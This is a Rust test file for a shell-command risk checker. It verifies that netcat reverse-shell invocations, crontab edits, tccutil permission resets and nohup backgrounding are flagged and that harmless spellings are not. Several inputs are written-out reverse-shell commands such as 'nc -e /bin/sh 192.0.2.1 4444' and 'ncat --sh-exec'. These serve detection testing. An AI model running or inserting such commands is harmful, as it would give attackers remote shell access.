use yopo_rs::check;

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn notes_do_not_change_the_label() {
    for input in ["system_profiler SPHardwareDataType", "ioreg -l"] {
        assert!(ids(input).contains(&"host-profile"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    assert!(ids("nohup sh -c 'ls' &").contains(&"background"));
    assert_eq!(check("nohup sh -c 'ls' &").risk(), "No warning signs found");
    assert!(!ids("nohup sh -c 'ls'").contains(&"background"));
    assert!(!ids("sh -c 'ls' &").contains(&"background"));
}

#[test]
fn background_looks_past_pipes_and_redirects() {
    for input in [
        "nohup ./agent > /tmp/log 2>&1 &",
        "nohup ./agent | tee /tmp/log &",
        "ls | nohup ./agent > /tmp/log &",
    ] {
        assert!(ids(input).contains(&"background"), "{input}");
    }
    for input in [
        "nohup ./agent && ls",
        "nohup ./agent > /tmp/log 2>&1",
        "nohup ./agent &> /tmp/log",
    ] {
        assert!(!ids(input).contains(&"background"), "{input}");
    }
}

#[test]
fn everyday_spellings_stay_quiet() {
    for input in [
        "nc -help",
        "nc -c mail.invalid 25",
        "nc -z mail.invalid 25",
        "ncat --source 192.0.2.1 mail.invalid 25",
        "ncat --proxy-type http mail.invalid 25",
        "crontab -l",
        "crontab -r",
        "crontab -e",
        "crontab -u root -l",
        "crontab -lu root",
        "tccutil help",
        "dscl . -read /Users/user",
    ] {
        let found = ids(input);
        for id in [
            "reverse-shell",
            "scheduled-task",
            "privacy-permissions",
            "password-validation",
        ] {
            assert!(!found.contains(&id), "{input}: {id}");
        }
    }
}

#[test]
fn netcat_letters_are_read_as_options_only_up_to_a_value() {
    for input in [
        "nc -e /bin/sh 192.0.2.1 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "nc -lve /bin/sh 4444",
        "nc -nve/bin/sh 192.0.2.1 4444",
        "ncat -c \"sh -i\" h 1",
        "ncat -lc 'sh'",
        "ncat -c'sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
    for input in [
        "nc -help",
        "nc -xproxy.example 192.0.2.1 80",
        "nc -lvnpe 4444",
        "nc -c mail.invalid 25",
    ] {
        assert!(!ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn sentences_about_a_command_do_not_name_a_change() {
    for input in ["crontab is a scheduler", "tccutil can reset permissions"] {
        let found = ids(input);
        assert!(!found.contains(&"scheduled-task"), "{input}");
        assert!(!found.contains(&"privacy-permissions"), "{input}");
    }
    assert!(ids("tccutil reset Camera com.example.app").contains(&"privacy-permissions"));
}

#[test]
fn an_attached_user_name_does_not_hide_the_table() {
    for input in [
        "crontab -uubuntu /tmp/jobs",
        "crontab -ulu /tmp/jobs",
        "crontab -lu root /tmp/jobs",
    ] {
        assert!(ids(input).contains(&"scheduled-task"), "{input}");
    }
}

#[test]
fn every_program_option_of_netcat_is_reported() {
    for input in [
        "nc -le /bin/sh 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "ncat -c 'sh -i' 192.0.2.1 4444",
        "ncat -lc 'sh -i' 4444",
        "ncat --exec /bin/sh 192.0.2.1 4444",
        "ncat --exec=/bin/sh 192.0.2.1 4444",
        "ncat --sh-exec='sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}
